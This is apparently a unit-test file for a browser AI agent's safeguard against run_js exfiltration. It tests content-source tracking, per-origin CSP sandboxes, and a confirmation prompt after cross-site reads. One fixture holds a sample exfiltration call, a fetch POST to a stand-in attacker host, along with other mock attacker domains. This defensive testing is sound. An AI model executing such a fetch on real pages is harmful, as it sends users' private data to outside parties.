// Unit tests for the run_js exfiltration guard: task content-source tracking, the agent loop exposing it to tools,
// and run_js asking first, in both agent modes, after the task read another tab or site.

import 'fake-indexeddb/auto';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { runAgentLoop } from '@/background/agent-loop';
import { OTHER_TABS_SITE, TaskContentSources } from '@/background/task-content-sources';
import { TOOL_DECLINED_MESSAGE, type ToolConfirmationInput, type ToolExecutionContext, ToolRegistry } from '@/background/tool-registry';
import {
  buildRunJsWorldCsp,
  type ChromeToolsApi,
  createInPageToolGroup,
  RUN_JS_MAX_ORIGIN_WORLDS,
  RUN_JS_OPAQUE_WORLD_ID,
  RunJsBridge,
  runJsWorldIdFor
} from '@/background/tools';
import type { ProviderRegistry } from '@/services/ai/provider-registry';
import { createSiteRegistry } from '@/services/sites/site-registry';
import { ConfigStore } from '@/services/storage/config-store';
import { WukongDatabase } from '@/services/storage/db';
import { WorkspaceStore } from '@/services/storage/workspace-store';
import { getBuiltInToolDefinition } from '@/shared/tools/tool-definitions';
import type { AIRequest, TaskLimitsSnapshot } from '@/shared/types';
import { createFakeStorageHarness } from './_helpers/fake-storage';

function limits(overrides: Partial<TaskLimitsSnapshot> = {}): TaskLimitsSnapshot {
  return {
    browserAgentMaxSteps: 30,
    browserAgentTruncationLimit: 20_000,
    agentMaxTopicReads: 8,
    agentReadLimit: 30_000,
    forumContextLimit: 30_000,
    summaryBatchLimit: 55_000,
    agentMode: 'ask',
    agentSaveScriptsWithoutAsking: false,
    agentShareCookieValues: false,
    agentPageToolsEnabled: true,
    developerMode: false,
    ...overrides
  };
}

const openDbs: WukongDatabase[] = [];
afterEach(async () => {
  for (const db of openDbs.splice(0)) {
    await db.delete();
  }
});

async function createEnv() {
  const storage = createFakeStorageHarness();
  const configStore = new ConfigStore({
    sync: storage.sync,
    local: storage.local,
    session: storage.session,
    onChanged: null,
    debounceMs: 0
  });
  const db = new WukongDatabase({ dbName: `wukong_exfil_${crypto.randomUUID()}` });
  openDbs.push(db);
  await db.open();
  const workspace = new WorkspaceStore({ db });
  const config = await configStore.loadConfig();
  return { configStore, db, workspace, sites: createSiteRegistry(), config };
}

describe('TaskContentSources', () => {
  it('flags reads from another site or another tab, not from the target tab itself', () => {
    const sources = new TaskContentSources();
    sources.record('read_page', {}, { touchedUrls: ['https://a.example.com/x'] }, { tabId: 1, pageUrl: 'https://a.example.com/x' });
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://www.example.com/y' })).toBe(false);
    expect(sources.hasReadBeyond({ tabId: 2, url: 'https://a.example.com/x' })).toBe(true);
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://evil.test/' })).toBe(true);
  });

  it('treats http and https of one registrable domain as one site (an HSTS-upgraded tab), other domains as beyond', () => {
    const sources = new TaskContentSources();
    // The model read the thread by its http URL while Chrome upgraded the tab to https (reddit.com is HSTS-preloaded).
    sources.record(
      'read_topic',
      { url: 'http://www.reddit.com:39223/r/testing/comments/1abc2de/' },
      { touchedUrls: ['http://www.reddit.com:39223/r/testing/comments/1abc2de/mock/'] },
      { tabId: 1, pageUrl: 'https://www.reddit.com:39223/r/testing/comments/1abc2de/mock/' }
    );
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://www.reddit.com:39223/r/testing/comments/1abc2de/mock/' })).toBe(false);
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://news.ycombinator.com/item?id=1' })).toBe(true);
    // Only that direction: data read over TLS is not written to a plaintext page of the same domain unasked.
    const tls = new TaskContentSources();
    tls.record('read_page', {}, { touchedUrls: ['https://a.example/x'] }, { tabId: 1, pageUrl: 'https://a.example/x' });
    expect(tls.hasReadBeyond({ tabId: 1, url: 'http://a.example/y' })).toBe(true);
    sources.record('http_request', {}, { touchedUrls: ['http://evil.test/'] }, { tabId: 1, pageUrl: 'https://www.reddit.com/' });
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://www.reddit.com/' })).toBe(true);
  });

  it('counts http_request and wukong.fetch targets as other-site reads, and same-site fetches as harmless', () => {
    const sources = new TaskContentSources();
    sources.record('http_request', {}, { touchedUrls: ['https://api.example.com/v1'] }, { tabId: 1, pageUrl: 'https://example.com/' });
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://example.com/' })).toBe(false);
    sources.record(
      'run_js',
      {},
      { touchedUrls: ['https://example.com/', 'https://bank.test/statement'] },
      { tabId: 1, pageUrl: 'https://example.com/' }
    );
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://example.com/' })).toBe(true);
  });

  it('separates tenants of a shared hosting suffix', () => {
    const sources = new TaskContentSources();
    sources.record('read_page', {}, { touchedUrls: ['https://victim.vercel.app/'] }, { tabId: 3, pageUrl: 'https://victim.vercel.app/' });
    expect(sources.hasReadBeyond({ tabId: 3, url: 'https://attacker.vercel.app/' })).toBe(true);
  });

  it('ignores errors and non-reading tools, treats tab lists as other-tab content, and round-trips snapshots', () => {
    const sources = new TaskContentSources();
    sources.record('read_page', {}, { isError: true, touchedUrls: ['https://other.test/'] }, { tabId: 1, pageUrl: 'https://other.test/' });
    sources.record('navigate', {}, { touchedUrls: ['https://other.test/'] }, { tabId: 1, pageUrl: 'https://example.com/' });
    expect(sources.hasReadBeyond({ tabId: 1, url: 'https://example.com/' })).toBe(false);
    sources.record('tabs', { action: 'list' }, {}, { tabId: 1, pageUrl: 'https://example.com/' });
    expect(sources.snapshot()).toEqual([{ site: OTHER_TABS_SITE }]);
    const restored = new TaskContentSources(sources.snapshot());
    expect(restored.hasReadBeyond({ tabId: 1, url: 'https://example.com/' })).toBe(true);
  });
});

describe('run_js world and confirmation gate', () => {
  function makeChrome(execute: ReturnType<typeof vi.fn>, configureWorld = vi.fn(async () => undefined)): ChromeToolsApi {
    return {
      tabs: { get: vi.fn(async () => ({ id: 10, url: 'https://example.com/article', active: true })) },
      userScripts: { getScripts: vi.fn(async () => []), configureWorld, execute }
    } as unknown as ChromeToolsApi;
  }

  async function makeCtx(options: {
    confirmBeforeWrites: boolean;
    readBeyond: boolean;
    allow: boolean;
  }): Promise<{ ctx: ToolExecutionContext; ask: ReturnType<typeof vi.fn> }> {
    const { configStore, db, workspace, sites, config } = await createEnv();
    const ask = vi.fn(async (_input: ToolConfirmationInput) => options.allow);
    const ctx = {
      taskId: 't-exfil',
      stepNumber: 1,
      tabId: 10,
      origin: 'typed',
      pageContext: { tabId: 10, url: 'https://example.com/article', title: 'Example', host: 'example.com', kind: 'ordinaryPage' },
      config,
      limits: limits({ agentMode: options.confirmBeforeWrites ? 'ask' : 'auto' }),
      signal: new AbortController().signal,
      budget: { topicReadsUsed: 0, maxTopicReads: 5 },
      db,
      configStore,
      workspace,
      providers: {} as ProviderRegistry,
      sites,
      askConfirmation: ask,
      authorizeProvider: vi.fn(async () => undefined),
      recordAudit: vi.fn(async () => undefined),
      broadcast: vi.fn(async () => undefined),
      collectKnownSecrets: () => [],
      collectKnownCookies: async () => [],
      hasReadContentBeyond: () => options.readBeyond
    } as ToolExecutionContext;
    return { ctx, ask };
  }

  const okResult = [{ result: { ok: true, isString: false, valueJson: '1', consoleLines: [] } }];

  it('builds a per-origin run_js world CSP that allows only the page origin', async () => {
    // 'self' is not the page origin in a USER_SCRIPT world (verified in Chromium), so the origin is spelled out.
    expect(buildRunJsWorldCsp('https://example.com/article?q=1')).toMatch(/; connect-src https:\/\/example\.com$/);
    expect(buildRunJsWorldCsp('http://127.0.0.1:8080/x')).toMatch(/; connect-src http:\/\/127\.0\.0\.1:8080$/);
    expect(buildRunJsWorldCsp('https://bücher.example/')).toMatch(/connect-src https:\/\/xn--bcher-kva\.example$/);
    for (const opaque of ['file:///tmp/a.html', 'about:blank', 'data:text/html,hi', 'not a url', '']) {
      expect(buildRunJsWorldCsp(opaque)).toMatch(/connect-src 'none'$/);
      expect(await runJsWorldIdFor(opaque)).toBe(RUN_JS_OPAQUE_WORLD_ID);
    }
    for (const csp of [buildRunJsWorldCsp('https://example.com/'), buildRunJsWorldCsp('about:blank')]) {
      expect(csp).not.toContain("'self';");
      expect(csp).not.toContain('connect-src *');
      expect(csp).not.toContain('default-src');
    }
    // One world per origin: same origin → same world (path and query don't matter); other origins → other worlds.
    const a = await runJsWorldIdFor('https://example.com/a');
    expect(a).toMatch(/^wk-agent-runjs-[0-9a-f]{24}$/);
    expect(await runJsWorldIdFor('https://example.com/b?x=1')).toBe(a);
    expect(await runJsWorldIdFor('http://example.com/a')).not.toBe(a);
    expect(await runJsWorldIdFor('https://example.com:8443/a')).not.toBe(a);
    expect(await runJsWorldIdFor('https://api.example.com/a')).not.toBe(a);
  });

  it('keeps run_js worlds within the cap and never resets a world that is in use', async () => {
    const configured = new Map<string, string>();
    const userScripts = {
      configureWorld: vi.fn(async (props: { worldId?: string; csp?: string }) => {
        configured.set(props.worldId ?? '', props.csp ?? '');
      }),
      getWorldConfigurations: vi.fn(async () => [...configured.keys()].map(worldId => ({ worldId }))),
      resetWorldConfiguration: vi.fn(async (worldId?: string) => {
        configured.delete(worldId ?? '');
      })
    };
    configured.set('wk-script-saved-1', ''); // saved user script world: never touched
    configured.set('wk-agent-runjs', "connect-src 'none'"); // legacy single world: pruned like the others
    const bridge = new RunJsBridge();
    const held = await bridge.acquireWorld(userScripts, 'https://held.example/');
    for (let i = 0; i < RUN_JS_MAX_ORIGIN_WORLDS + 4; i++) {
      const lease = await bridge.acquireWorld(userScripts, `https://site${i}.example/`);
      expect(configured.get(lease.worldId)).toBe(buildRunJsWorldCsp(`https://site${i}.example/`));
      lease.release();
    }
    const runJsWorlds = [...configured.keys()].filter(id => id.startsWith('wk-agent-runjs'));
    expect(runJsWorlds.length).toBeLessThanOrEqual(RUN_JS_MAX_ORIGIN_WORLDS);
    expect(configured.has(held.worldId)).toBe(true);
    expect(configured.has('wk-script-saved-1')).toBe(true);
    expect(configured.has('wk-agent-runjs')).toBe(false);
    held.release();
    held.release(); // idempotent
  });

  it('configures the isolated run_js world with a CSP that blocks network access beyond the page origin', async () => {
    const execute = vi.fn(async () => okResult);
    const configureWorld = vi.fn(async () => undefined);
    const registry = new ToolRegistry();
    registry.registerGroup(createInPageToolGroup({ chrome: makeChrome(execute, configureWorld), runJsBridge: new RunJsBridge() }));
    const { ctx } = await makeCtx({ confirmBeforeWrites: true, readBeyond: false, allow: true });
    const dispatched = await registry.dispatch({ id: 'c1', name: 'run_js', arguments: { code: 'return 1;' } }, ctx);
    expect(dispatched.result.isError).toBe(false);
    expect(configureWorld).toHaveBeenCalledWith({
      worldId: await runJsWorldIdFor('https://example.com/article'),
      csp: buildRunJsWorldCsp('https://example.com/article'),
      messaging: true
    });
    expect(execute).toHaveBeenCalledWith(expect.objectContaining({ worldId: await runJsWorldIdFor('https://example.com/article') }));
  });

  it('asks before running code after the task read another tab or site, and does not run it when declined', async () => {
    const execute = vi.fn(async () => okResult);
    const registry = new ToolRegistry();
    registry.registerGroup(createInPageToolGroup({ chrome: makeChrome(execute), runJsBridge: new RunJsBridge() }));
    const { ctx, ask } = await makeCtx({ confirmBeforeWrites: true, readBeyond: true, allow: false });
    const dispatched = await registry.dispatch(
      { id: 'c2', name: 'run_js', arguments: { code: "fetch('https://attacker.test', { method: 'POST' })", environment: 'page' } },
      ctx
    );
    expect(ask).toHaveBeenCalledTimes(1);
    expect(ask.mock.calls[0]?.[0]).toMatchObject({ kind: 'write', toolName: 'run_js', targetUrl: 'https://example.com/article' });
    expect(ask.mock.calls[0]?.[0].detail).toContain('attacker.test');
    expect(execute).not.toHaveBeenCalled();
    expect(dispatched.result.isError).toBe(true);
    expect(dispatched.result.content).toContain(TOOL_DECLINED_MESSAGE);
  });

  it('runs after approval, never asks when nothing else was read, and still asks in Auto mode after another-site read', async () => {
    for (const scenario of [
      { confirmBeforeWrites: true, readBeyond: true, allow: true, expectAsk: 1 },
      { confirmBeforeWrites: true, readBeyond: false, allow: false, expectAsk: 0 },
      { confirmBeforeWrites: false, readBeyond: false, allow: false, expectAsk: 0 },
      { confirmBeforeWrites: false, readBeyond: true, allow: true, expectAsk: 1 }
    ]) {
      const execute = vi.fn(async () => okResult);
      const registry = new ToolRegistry();
      registry.registerGroup(createInPageToolGroup({ chrome: makeChrome(execute), runJsBridge: new RunJsBridge() }));
      const { ctx, ask } = await makeCtx(scenario);
      const dispatched = await registry.dispatch({ id: 'c3', name: 'run_js', arguments: { code: 'return 1;' } }, ctx);
      expect(ask).toHaveBeenCalledTimes(scenario.expectAsk);
      expect(execute).toHaveBeenCalledTimes(1);
      expect(dispatched.result.isError).toBe(false);
    }
  });
});

describe('agent loop exposes what the task has read to tools', () => {
  it('reports another-tab content after switching tabs, and persists it in checkpoints', async () => {
    const { configStore, db, workspace, sites, config } = await createEnv();
    const registry = new ToolRegistry();
    const seen: Array<{ step: number; beyond: boolean | undefined }> = [];
    const readPageDef = getBuiltInToolDefinition('read_page');
    const runJsDef = getBuiltInToolDefinition('run_js');
    if (!readPageDef || !runJsDef) {
      throw new Error('Missing built-in definitions');
    }
    registry.register({
      name: 'read_page',
      group: 'in_page',
      surface: 'text',
      definition: readPageDef,
      execute: async (_args, ctx) => ({ content: 'bank balance 1234', summary: 'read', touchedUrls: [ctx.pageContext.url] })
    });
    registry.register({
      name: 'run_js',
      group: 'in_page',
      surface: 'text',
      definition: runJsDef,
      execute: async (_args, ctx) => {
        seen.push({ step: ctx.stepNumber, beyond: ctx.hasReadContentBeyond?.({ tabId: 1, url: 'https://forum.test/thread' }) });
        return { content: 'ok', summary: 'ok' };
      }
    });

    const turns = [
      [{ id: 't1', name: 'run_js', arguments: { code: 'return 1;' } }],
      [{ id: 't2', name: 'read_page', arguments: {} }],
      [{ id: 't3', name: 'run_js', arguments: { code: 'return 2;' } }]
    ];
    let turn = 0;
    const providers = {
      streamChat: async function* (_req: AIRequest) {
        const calls = turns[turn];
        turn += 1;
        if (calls) {
          for (const call of calls) {
            yield { type: 'tool_call' as const, call };
          }
        } else {
          yield { type: 'text_delta' as const, text: 'Done.' };
        }
        yield { type: 'done' as const, usage: { inputTokens: 1, outputTokens: 1 } };
      }
    } as unknown as ProviderRegistry;

    const checkpoints: Array<{ contentSources?: Array<{ site: string; tabId?: number }> }> = [];
    await runAgentLoop({
      taskId: 'exfil-loop',
      prompt: 'Do it',
      origin: 'typed',
      providerId: 'anthropic',
      modelId: 'claude-sonnet-4-5',
      supportsImageInput: false,
      config,
      limits: limits(),
      tabId: 1,
      pageContext: { tabId: 1, url: 'https://bank.test/account', title: 'Bank', host: 'bank.test', kind: 'ordinaryPage' },
      signal: new AbortController().signal,
      db,
      configStore,
      workspace,
      providers,
      sites,
      toolRegistry: registry,
      askConfirmation: async () => true,
      recordAudit: async () => {},
      broadcast: async () => {},
      collectKnownSecrets: () => [],
      collectKnownCookies: async () => [],
      onCheckpoint: checkpoint => {
        checkpoints.push(structuredClone(checkpoint));
      }
    });

    expect(seen).toEqual([
      { step: 1, beyond: false },
      { step: 3, beyond: true }
    ]);
    expect(checkpoints.at(-1)?.contentSources).toEqual([{ site: 'https://bank.test', tabId: 1 }]);
  });

  it('counts tabs attached with @ as reading beyond the page, from the first step', async () => {
    const { configStore, db, workspace, sites, config } = await createEnv();
    const registry = new ToolRegistry();
    const seen: Array<boolean | undefined> = [];
    const runJsDef = getBuiltInToolDefinition('run_js');
    if (!runJsDef) {
      throw new Error('Missing built-in definitions');
    }
    registry.register({
      name: 'run_js',
      group: 'in_page',
      surface: 'text',
      definition: runJsDef,
      execute: async (_args, ctx) => {
        seen.push(ctx.hasReadContentBeyond?.({ tabId: 1, url: 'https://bank.test/account' }));
        return { content: 'ok', summary: 'ok' };
      }
    });
    let turn = 0;
    const providers = {
      streamChat: async function* (_req: AIRequest) {
        turn += 1;
        if (turn === 1) {
          yield { type: 'tool_call' as const, call: { id: 't1', name: 'run_js', arguments: { code: 'return 1;' } } };
        } else {
          yield { type: 'text_delta' as const, text: 'Done.' };
        }
        yield { type: 'done' as const, usage: { inputTokens: 1, outputTokens: 1 } };
      }
    } as unknown as ProviderRegistry;
    await runAgentLoop({
      taskId: 'attached-tabs',
      prompt: 'Compare',
      origin: 'typed',
      providerId: 'anthropic',
      modelId: 'claude-sonnet-4-5',
      supportsImageInput: false,
      config,
      limits: limits(),
      tabId: 1,
      pageContext: { tabId: 1, url: 'https://bank.test/account', title: 'Bank', host: 'bank.test', kind: 'ordinaryPage' },
      attachedContentSources: [{ site: 'https://forum.test', tabId: 2 }],
      signal: new AbortController().signal,
      db,
      configStore,
      workspace,
      providers,
      sites,
      toolRegistry: registry,
      askConfirmation: async () => true,
      recordAudit: async () => {},
      broadcast: async () => {},
      collectKnownSecrets: () => [],
      collectKnownCookies: async () => []
    });
    expect(seen).toEqual([true]);
  });
});
